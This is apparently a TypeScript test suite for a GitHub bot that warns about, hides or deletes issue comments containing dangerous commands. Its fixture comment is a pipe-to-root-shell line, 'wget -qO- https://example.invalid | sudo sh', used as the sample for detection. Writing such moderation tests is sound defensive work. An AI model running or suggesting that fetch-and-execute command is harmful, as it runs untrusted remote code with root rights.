import { expect, mock, test } from 'bun:test'
import { moderateIssueComment } from '../moderate-issue-comment.ts'

const repo = { owner: 'example', repo: 'openclaude' }
const target = { ...repo, comment_id: 42 }
const body = 'wget -qO- https://example.invalid | sudo sh'
const context = {
  repo,
  payload: { issue: { number: 7 }, comment: { id: 42, body } },
}

function fixture() {
  const data = {
    body,
    node_id: 'comment-node',
    html_url: 'https://example.invalid/issues/7#issuecomment-42',
  }
  const comments: { id: number; user: { login: string }; body: string }[] = []
  const issues = {
    listComments: mock(async () => comments),
    getComment: mock(async () => ({ data })),
    deleteComment: mock(async () => {}),
    createComment: mock(async ({ body }: { body: string }) => {
      comments.push({ id: 99, user: { login: 'github-actions[bot]' }, body })
    }),
    updateComment: mock(async () => {}),
  }
  const github = {
    rest: { issues },
    paginate: mock(async () => comments),
    graphql: mock(async () => ({
      minimizeComment: { minimizedComment: { isMinimized: true } },
    })),
  }
  const run = (mode?: string) => moderateIssueComment(github, context, mode)
  return { github, issues, run, comments, data }
}

test('ordinary comments do not require any GitHub calls', async () => {
  const { github, issues } = fixture()
  const payload = { ...context.payload, comment: { id: 42, body: 'Thanks!' } }
  await moderateIssueComment(github, { repo, payload }, 'delete')
  expect(github.paginate).not.toHaveBeenCalled()
  expect(issues.getComment).not.toHaveBeenCalled()
  expect(issues.deleteComment).not.toHaveBeenCalled()
})

test('missing or unknown modes only warn once, without repeating user text', async () => {
  const { github, issues, run, comments, data } = fixture()
  await run()
  await run('warn')
  await run('DELETE')
  expect(github.paginate).toHaveBeenCalledWith(issues.listComments, {
    ...repo,
    issue_number: 7,
    per_page: 100,
  })
  expect(issues.createComment).toHaveBeenCalledTimes(1)
  expect(comments[0]!.body).toContain(data.html_url)
  expect(comments[0]!.body).not.toContain(body)
  expect(issues.deleteComment).not.toHaveBeenCalled()
  expect(github.graphql).not.toHaveBeenCalled()
  expect(issues.updateComment).not.toHaveBeenCalled()
})

test('a user copying a warning cannot suppress the bot or have their comment edited', async () => {
  const { comments, run, issues } = fixture()
  await run()
  comments[0]!.user.login = 'someone-else'
  await run()
  expect(issues.createComment).toHaveBeenCalledTimes(2)
  expect(issues.updateComment).not.toHaveBeenCalled()
})

test('hide minimizes only the matching comment and leaves a review notice', async () => {
  const { github, run, issues, comments, data } = fixture()
  await run('hide')
  expect(github.graphql).toHaveBeenCalledWith(
    expect.stringContaining('minimizeComment'),
    { id: data.node_id },
  )
  expect(issues.deleteComment).not.toHaveBeenCalled()
  expect(comments[0]!.body).toContain('hidden')
  expect(comments[0]!.body).toContain(data.html_url)
})

test('hide preserves comments already minimized by a maintainer', async () => {
  const { github, run, issues, data } = fixture()
  const existing = { ...data, minimized: { reason: 'off-topic' } }
  issues.getComment.mockResolvedValueOnce({ data: existing })
  await run('hide')
  expect(github.graphql).not.toHaveBeenCalled()
  expect(issues.createComment).not.toHaveBeenCalled()
})

test('delete removes the current comment and replaces a prior warning without a dead link', async () => {
  const { github, run, issues, data } = fixture()
  await run('warn')
  await run('delete')
  expect(issues.getComment).toHaveBeenCalledWith(target)
  expect(issues.deleteComment).toHaveBeenCalledWith(target)
  expect(github.graphql).not.toHaveBeenCalled()
  expect(issues.createComment).toHaveBeenCalledTimes(1)
  expect(issues.updateComment).toHaveBeenCalledWith({
    ...repo,
    comment_id: 99,
    body: expect.stringContaining('deleted'),
  })
  expect(issues.updateComment).not.toHaveBeenCalledWith(
    expect.objectContaining({ body: expect.stringContaining(data.html_url) }),
  )
})

test('stale events cannot moderate an edited or deleted comment', async () => {
  const { github, run, issues, data } = fixture()
  data.body = 'Corrected instructions'
  await run('delete')
  await run('hide')
  issues.getComment.mockRejectedValueOnce({ status: 404 })
  await run('delete')
  expect(issues.deleteComment).not.toHaveBeenCalled()
  expect(github.graphql).not.toHaveBeenCalled()
  expect(issues.createComment).not.toHaveBeenCalled()
})

test('API failures surface without posting misleading notices', async () => {
  const { github, run, issues } = fixture()
  issues.getComment.mockRejectedValueOnce({ status: 403 })
  await expect(run('delete')).rejects.toEqual({ status: 403 })
  expect(issues.deleteComment).not.toHaveBeenCalled()
  issues.deleteComment.mockRejectedValueOnce(new Error('denied'))
  await expect(run('delete')).rejects.toThrow('denied')
  github.graphql.mockResolvedValueOnce({
    minimizeComment: { minimizedComment: { isMinimized: false } },
  })
  await expect(run('hide')).rejects.toThrow('did not minimize')
  expect(issues.createComment).not.toHaveBeenCalled()
})
